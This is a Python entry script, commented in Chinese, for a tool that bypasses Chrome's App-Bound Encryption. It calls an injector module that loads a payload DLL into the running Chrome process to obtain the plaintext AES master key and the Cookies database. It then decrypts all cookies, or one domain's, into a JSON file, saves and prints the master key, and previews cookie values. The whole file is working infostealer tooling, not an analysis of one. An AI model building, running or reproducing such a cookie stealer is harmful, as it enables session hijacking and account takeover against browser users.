"""
run.py — Chrome ABE 解密器入口脚本（分离版）
==============================================

本脚本是分离版（separated/）的唯一入口，协调调用：
    1. injector.py     - 进程注入，获取明文 AES 主密钥和 Cookies 数据库
    2. decrypt_cookies.py - 解密 Cookie 并输出 JSON

使用方式：
    python run.py
    python run.py --domain google           # 过滤 google 域名
    python run.py                           # 不传 --domain 则导出全部 cookie
    python run.py --payload /path/to/dll    # 指定 DLL 路径
    python run.py --out /tmp/cookies.json   # 指定输出路径

前提条件：
    1. payload_dll.dll 已编译（见 PAYLOAD_DLL 常量）
    2. Chrome 正在运行（需要 Browser 主进程存在）
    3. 以管理员权限运行本脚本（Administrator / High IL）
    4. 已安装 pycryptodome：pip install pycryptodome

【分离版 vs 合并版的选择】

    分离版（本目录）：
    + 各模块职责清晰，便于单独测试和修改
    + decrypt_cookies.py 可独立运行，无需重新注入即可解密
    + 代码结构更易维护

    合并版（combined/all_in_one.py）：
    + 单文件，方便分发和部署
    + 无需处理模块间依赖
    + 适合一次性使用场景
"""

import argparse
import os
import sys
import tempfile

# ── 将 separated/ 目录加入 Python 模块搜索路径 ────────────────────────────────
# run.py 位于 separated/ 目录下，直接导入同目录的模块
_THIS_DIR = os.path.dirname(os.path.abspath(__file__))
if _THIS_DIR not in sys.path:
    sys.path.insert(0, _THIS_DIR)

# ── 导入分离的功能模块 ────────────────────────────────────────────────────────
from injector import run_injection                       # 注入 + 获取数据
from decrypt_cookies import (
    read_encrypted_key,                                  # 读取加密密钥
    decrypt_and_save,                                    # 解密并保存 JSON
    save_master_key,                                     # 保存主密钥到文件
)


# ──────────────────────────────────────────────────────────────────────────────
# 默认配置常量
# ──────────────────────────────────────────────────────────────────────────────

# payload_dll.dll 的默认路径（编译好的注入载荷）
DEFAULT_PAYLOAD_DLL = r"D:\ClaudeCode-Home\JoyAI\abe_decrypt\bin\payload_dll.dll"

# Chrome User Data 目录（包含 Local State 和 Cookies 数据库）
DEFAULT_USER_DATA = os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data")

# Local State 文件（包含 app_bound_encrypted_key）
DEFAULT_LOCAL_STATE = os.path.join(DEFAULT_USER_DATA, "Local State")

# 默认域名过滤（空字符串=不过滤，导出全部 cookie）
DEFAULT_DOMAIN = ""

# 默认 JSON 输出路径
DEFAULT_OUT_JSON = os.path.join(tempfile.gettempdir(), "abe_cookies.json")


def parse_args():
    """解析命令行参数"""
    parser = argparse.ArgumentParser(
        description="Chrome ABE Cookie 解密器（分离版）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
示例：
  python run.py                           # 使用默认参数
  python run.py --domain google           # 只提取 google 域名的 Cookie
  python run.py --domain ""               # 提取所有域名的 Cookie
  python run.py --out C:\\Temp\\out.json  # 指定输出路径
        """
    )
    parser.add_argument(
        "--payload", default=DEFAULT_PAYLOAD_DLL,
        help=f"payload_dll.dll 路径（默认: {DEFAULT_PAYLOAD_DLL}）"
    )
    parser.add_argument(
        "--local-state", default=DEFAULT_LOCAL_STATE,
        help=f"Chrome Local State 文件路径（默认: {DEFAULT_LOCAL_STATE}）"
    )
    parser.add_argument(
        "--domain", default=DEFAULT_DOMAIN,
        help="域名过滤关键词（LIKE 匹配），不传或传空字符串则导出全部 cookie"
    )
    parser.add_argument(
        "--out", default=DEFAULT_OUT_JSON,
        help=f"输出 JSON 文件路径（默认: {DEFAULT_OUT_JSON}）"
    )
    parser.add_argument(
        "--save-key", action="store_true",
        help="是否保存 AES 主密钥到 .bin 文件（默认: 是）"
    )
    return parser.parse_args()


def main():
    """
    主流程：
        1. 解析参数
        2. 验证前提条件（管理员权限、文件存在）
        3. 读取加密密钥（从 Local State）
        4. 执行注入（injector.run_injection）→ 获取明文主密钥 + Cookies DB
        5. 解密 Cookie → 输出 JSON
    """
    args = parse_args()

    print("=" * 60)
    print("  Chrome ABE Cookie 解密器（分离版）")
    print("=" * 60)

    # ── 验证 payload DLL 存在 ──────────────────────────────────────────────────
    if not os.path.isfile(args.payload):
        sys.exit(
            f"[!] 找不到 payload DLL: {args.payload}\n"
            f"    请先编译 payload_dll.dll 或使用 --payload 指定路径"
        )

    # ── 验证 Local State 文件存在 ─────────────────────────────────────────────
    if not os.path.isfile(args.local_state):
        sys.exit(
            f"[!] 找不到 Local State: {args.local_state}\n"
            f"    请确认 Chrome 已安装且 --local-state 路径正确"
        )

    # ── 步骤 1：读取加密密钥 ──────────────────────────────────────────────────
    print(f"\n[步骤1] 读取加密密钥: {args.local_state}")
    try:
        enc_key = read_encrypted_key(args.local_state)
    except Exception as e:
        sys.exit(f"[!] 读取加密密钥失败: {e}")
    print(f"  加密密钥: {len(enc_key)} 字节")

    # ── 步骤 2：注入 + 获取数据 ───────────────────────────────────────────────
    print(f"\n[步骤2] 开始注入流程")
    print(f"  Payload DLL: {args.payload}")
    print(f"  域名过滤: '{args.domain}' {'（全部）' if not args.domain else ''}")

    try:
        master_key, cookies_data = run_injection(
            payload_dll_path=args.payload,
            enc_key=enc_key,
            domain_filter=args.domain,
        )
    except SystemExit:
        raise   # 保留 sys.exit 的错误信息
    except Exception as e:
        sys.exit(f"[!] 注入流程失败: {e}")

    print(f"\n[+] 成功获取:")
    print(f"  主密钥: {master_key.hex()}")
    print(f"  Cookies DB: {len(cookies_data)} 字节")

    # ── 步骤 3：可选保存主密钥 ────────────────────────────────────────────────
    key_path = save_master_key(master_key)
    print(f"  主密钥已保存: {key_path}")

    # ── 步骤 4：解密 Cookie ────────────────────────────────────────────────────
    print(f"\n[步骤3] 解密 Cookie")
    try:
        results = decrypt_and_save(
            master_key=master_key,
            cookies_data=cookies_data,
            domain_filter=args.domain,
            out_json=args.out,
        )
    except Exception as e:
        sys.exit(f"[!] Cookie 解密失败: {e}")

    # ── 完成 ──────────────────────────────────────────────────────────────────
    print("\n" + "=" * 60)
    print(f"  完成！共解密 {len(results)} 条 Cookie")
    print(f"  输出文件: {args.out}")
    print("=" * 60)

    # 打印前几条预览
    if results:
        print("\n前3条 Cookie 预览：")
        for i, c in enumerate(results[:3]):
            print(f"  [{i+1}] {c['domain']}  {c['name']} = {c['value'][:50]}...")


if __name__ == "__main__":
    main()
